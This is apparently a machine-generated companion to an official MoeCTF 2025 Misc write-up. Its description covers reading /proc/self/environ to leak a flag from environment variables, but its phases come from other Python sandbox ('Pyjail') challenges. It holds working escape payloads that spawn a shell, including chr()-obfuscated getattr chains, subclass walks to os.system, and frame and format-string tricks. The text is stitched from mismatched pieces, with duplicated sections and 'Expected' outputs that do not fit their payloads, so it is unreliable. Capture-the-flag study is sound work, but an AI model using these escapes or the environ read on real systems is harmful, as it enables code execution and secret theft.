# 哈基米难没露躲

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3917AA646033508A`
> Repository: XDSEC/MoeCTF_2025
> Original path: official_writeups/Misc/Writeup.md
> Source: https://github.com/XDSEC/MoeCTF_2025/blob/da9e708029f4666da270064c5776ddd29c61dd6f/official_writeups/Misc/Writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** MoeCTF 2025
**Difficulty:** 

## Description

做题环境配置相关内容已在题目描述中存在，此处不再赘述。 在本平台中，在线环境的题目使用 Docker 进行部署和管理，在启动 Docker 容器时，会向容器的环境变量中注入 FLAG，因此本题仅需猜测环境变量作为文件的位置即可。 Linux 遵循“一切皆文件”的设计理念，将系统资源（硬件、进程信息等）抽象为文件进行访问。而在这其中有： /proc 是一个特殊的虚拟文件系统，它动态提供运行中进程的信息。 /proc/self 是一个符号链接，总是指向当前访问它的进程自身的信息目录。 /proc/self/environ 这个“文件”则包含了当前进程的所有环境变量。 这时我们输入 /proc/self/environ 时，就能读取到包含 FLAG 的环境变量。

## Concept

做题环境配置相关内容已在题目描述中存在，此处不再赘述。 在本平台中，在线环境的题目使用 Docker 进行部署和管理，在启动 Docker 容器时，会向容器的环境变量中注入 FLAG，因此本题仅需猜测环境变量作为文件的位置即可。 Linux 遵循“一切皆文件”的设计理念，将系统资源（硬件、进程信息等）抽象为文件进行访问。而在这其中有： /proc 是一个特殊的虚拟文件系统，它动态提供运行中进程的信息。 /proc/self 是一个符号链接，总是指向当前访问它的进程自身的信息目录。 /proc/self/environ 这个“文件”则包含了当前进程的所有环境变量。 这时我们输入 /proc/self/environ 时，就能读取到包含 FLAG 的环境变量。

## Objective

Reproduce the documented solution for 哈基米难没露躲 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 方法 2
- 方法 2 (command 2)
- Pyjail 3
- 栈帧来源

## Tools

python, strings, file, binwalk, wireshark, git, docker

## Phases

### analysis: 方法 2

有个内置函数叫 globals()，能看下全局变量里有什么： 那我们就有目标了：globals().get('builtins').import('os').system('sh') 过滤了 []，那么我们获取字典的值需要改用 get 方法 过滤了 .，那么我们需要用 getattr 替换 过滤了 '"，那就用 chr() 拼接 稍微改写得到：getattr(getattr(getattr(globals(),'get')('builtins'),'import')('os'),'system')('sh') 写一个将字符串转换为 chr() 函数调用的形式的脚本： 然后用这个脚本将所有的字符串改写成 chr() 调用的形式，构造出如下 payload

```python
def string_to_chr(input_string):
    """
    将字符串转换为 chr() 函数调用的形式
    例如: "__import__('os').system('sh')" -> "chr(95)+chr(95)+chr(105)+chr(109)+..."
    """
    if not input_string:
        return ""
    
    chr_parts = []
    for char in input_string:
        ascii_value = ord(char)
        chr_parts.append(f"chr({ascii_value})")
    
    return "+".join(chr_parts)
```

**Expected:** Give me your code: print(globals())
{'__name__': '__main__', '__doc__': None, '__package__': None, '__loader__': , '__spec__': None, '__annotations__': {}, '__builtins__': , '__file__': '/proc/self/fd/4', '__cached__': None, 'chall': , 'handle': , 'daemon_main': }

### analysis: 方法 2 (command 2)

有个内置函数叫 globals()，能看下全局变量里有什么： 那我们就有目标了：globals().get('builtins').import('os').system('sh') 过滤了 []，那么我们获取字典的值需要改用 get 方法 过滤了 .，那么我们需要用 getattr 替换 过滤了 '"，那就用 chr() 拼接 稍微改写得到：getattr(getattr(getattr(globals(),'get')('builtins'),'import')('os'),'system')('sh') 写一个将字符串转换为 chr() 函数调用的形式的脚本： 然后用这个脚本将所有的字符串改写成 chr() 调用的形式，构造出如下 payload

```python
getattr(getattr(getattr(globals(),chr(103)+chr(101)+chr(116))(chr(95)+chr(95)+chr(98)+chr(117)+chr(105)+chr(108)+chr(116)+chr(105)+chr(110)+chr(115)+chr(95)+chr(95)),chr(95)+chr(95)+chr(105)+chr(109)+chr(112)+chr(111)+chr(114)+chr(116)+chr(95)+chr(95))(chr(111)+chr(115)),chr(115)+chr(121)+chr(115)+chr(116)+chr(101)+chr(109))(chr(115)+chr(104))
```

**Expected:** Give me your code: print(globals())
{'__name__': '__main__', '__doc__': None, '__package__': None, '__loader__': , '__spec__': None, '__annotations__': {}, '__builtins__': , '__file__': '/proc/self/fd/4', '__cached__': None, 'chall': , 'handle': , 'daemon_main': }

### analysis: Pyjail 3

这道题目禁用了 builtins，但可以通过 Python 的对象继承链来绕过限制。核心思路是利用字符串对象向上追溯到 object 基类，再通过其所有子类找到可以访问到危险函数的类。 具体来说，"".class.base 获取了 object 基类，通过 subclasses() 可以列出所有继承自 object 的子类。在这些子类中，_wrap_close 类的初始化方法 init 拥有 globals 属性，这个属性包含了该方法定义时所在模块的全局命名空间。关键是这个全局命名空间中包含了 system 函数（来自 os 模块），可以直接用来执行系统命令。 整个 payload 使用列表推导式筛选出名为 _wrap_close 的类，取其 init.globals 字典，从中提取 system 函数并执行 sh 命令来获取 shell。这种方法绕过了 builtins 的限制，通过 Python 内部机制实现了代码执行。

**Expected:** [x.__init__.__globals__ for x in "".__class__.__base__.__subclasses__() if x.__name__ == "_wrap_close"][0]["system"]("sh")

### analysis: 栈帧来源

正常情况下，我们使用 sys 模块来获得某些栈帧。但在 CTF 情景下，我们一般使用生成器和异常的相关属性来获取栈帧。 生成器栈帧逃逸同样可以看上述博客，这里给个例子： 而异常栈帧逃逸我也给个例子，具体情况自己查询相关内容；

```python
def f():
    global x, frame
    frame = x.gi_frame
    # 生成器未运行或运行结束的时候 x.gi_frame 是 none，但是运行和暂停时不是
    
    frame = frame.f_back # 一定要在这里访问 f_back 拿到生成器调用者帧
    # 不然运行到 yield 处生成器调用者帧就被置空了，会拿到 none
    
    yield "暂停点1" # 生成器运行到此处暂停，下次从这里继续运行
    yield "暂停点2"
x = f()
x.send(None) # 启动生成器
# 等价于 next(x)，但是 next 是内置函数，有些环境会限制
raise Exception(frame.f_globals)  # 成功抛出调用环境的全局变量
```

### analysis: 栈帧来源 (command 2)

正常情况下，我们使用 sys 模块来获得某些栈帧。但在 CTF 情景下，我们一般使用生成器和异常的相关属性来获取栈帧。 生成器栈帧逃逸同样可以看上述博客，这里给个例子： 而异常栈帧逃逸我也给个例子，具体情况自己查询相关内容；

```python
try:
    raise Exception()
except Exception as e:
    tb = e.__traceback__
    frame = tb.tb_frame
```

### analysis: Pyjail 5

用 AST 禁止了所有用 . 的属性访问。 查看这个博客的第一节，我们可以使用如下语句来绕过这个限制。 然后我们可以将 Pyjail 4 的 Payload 改成这样：

```python
class Foo:
    bar = 114514
foo = Foo()

match foo:
    case Foo(bar=val): # Foo 为 foo 对应的类，可用 object 替换
        print(val) # val 即为 foo.bar
```

### analysis: Pyjail 5 (command 2)

用 AST 禁止了所有用 . 的属性访问。 查看这个博客的第一节，我们可以使用如下语句来绕过这个限制。 然后我们可以将 Pyjail 4 的 Payload 改成这样：

```python
def f():
    global x, frame

    # frame = x.gi_frame
    match x:
        case object(gi_frame=val):
            frame = val

    # while frame.f_back: # 向上回溯到最外层
    #     frame = frame.f_back 
    tmp = frame
    while tmp:
        frame = tmp
        match frame:
            case object(f_back=val):
                tmp = val

    yield
x = f()

# x.send(None)
match x:
    case object(send=val):
        val(None)

# builtins = frame.f_globals['__builtins__']
match frame: # type: ignore 防止 Pylance 报错，因为 frame 是动态生成的
    case object(f_globals=val):
        builtins = val['__builtins__']

# getattr = builtins.getattr # 恢复 getattr 方法，从而避免直接访问 __import__ 属性
match builtins:
    case object(getattr=val):
        myGetattr = val

myGetattr(myGetattr(builtins, '__import__')('os'),('system'))('sh')
```

### analysis: Pyjail 6

本题的 builtins 里没有 object 类了，无法用上题的办法，怎么办呢？还有一种办法来访问属性，在国外博客的 getting attributes 看见的代码，加点注释放在下面： 但要实现这个，我们得拿到 format 方法和 obj 方法。你猜怎么着？这两个方法对应的实例所在的类在 builtins 里都有！结合上题： 然后我们重写，不拿 obj.doc，而是拿一个访问属性的方法：

```python
try:
    "{0.__doc__.lol}".format(())
    # 尝试格式化传入的第一个参数的 __doc__ 属性的 lol 属性
    # 但 lol 属性不存在，因此会引发 AttributeError
except Exception as e:
    a = e.obj
    print(a) # 拿到 ().__doc__
```

**Expected:** try:
    s = "{0.__class__.__base__.__getattribute__.x}"
    match s:
        case str(format=val): # type: ignore
            val(114514)
except Exception as e:
    match e:
        case Exception(obj=val):
            myGetattr = val # 拿到 object 类的 __getattribute__ 函数

# 之后便可以继续栈帧逃逸，或者直接类继承关系逃逸，这里我用继承关系逃逸
[myGetattr(myGetattr(x,'__init__'), '__globals__') for x in myGetattr(myGetattr(myGetattr('', '__class__'), '__base__'), '__subclasses__')() if myGetattr(x, '__name__') == '_wrap_close'][0]["system"]("sh")

# 也可以不用列表推导式
# for x in myGetattr(myGetattr(myGetattr('', '__class__'), '__base__'), '__subclasses__')():
#     if myGetattr(x, '__name__') == '_wrap_close':
#         globals_dict = myGetattr(myGetattr(x, '__init__'), '__globals__')
#         globals_dict['system']('sh')
#         break

### analysis: Pyjail 6 (command 2)

本题的 builtins 里没有 object 类了，无法用上题的办法，怎么办呢？还有一种办法来访问属性，在国外博客的 getting attributes 看见的代码，加点注释放在下面： 但要实现这个，我们得拿到 format 方法和 obj 方法。你猜怎么着？这两个方法对应的实例所在的类在 builtins 里都有！结合上题： 然后我们重写，不拿 obj.doc，而是拿一个访问属性的方法：

```python
try:
    s = "{0.__doc__.lol}"
    match s:
        case str(format=val):
            val(obj)
except Exception as e:
    match e:
        case Exception(obj=val):
            print(val) # 拿到 obj.__doc__
```

**Expected:** try:
    s = "{0.__class__.__base__.__getattribute__.x}"
    match s:
        case str(format=val): # type: ignore
            val(114514)
except Exception as e:
    match e:
        case Exception(obj=val):
            myGetattr = val # 拿到 object 类的 __getattribute__ 函数

# 之后便可以继续栈帧逃逸，或者直接类继承关系逃逸，这里我用继承关系逃逸
[myGetattr(myGetattr(x,'__init__'), '__globals__') for x in myGetattr(myGetattr(myGetattr('', '__class__'), '__base__'), '__subclasses__')() if myGetattr(x, '__name__') == '_wrap_close'][0]["system"]("sh")

# 也可以不用列表推导式
# for x in myGetattr(myGetattr(myGetattr('', '__class__'), '__base__'), '__subclasses__')():
#     if myGetattr(x, '__name__') == '_wrap_close':
#         globals_dict = myGetattr(myGetattr(x, '__init__'), '__globals__')
#         globals_dict['system']('sh')
#         break

## Source

- Repository: `XDSEC/MoeCTF_2025`
- Path: `official_writeups/Misc/Writeup.md`
- Commit: `da9e708029f4666da270064c5776ddd29c61dd6f`
- URL: https://github.com/XDSEC/MoeCTF_2025/blob/da9e708029f4666da270064c5776ddd29c61dd6f/official_writeups/Misc/Writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
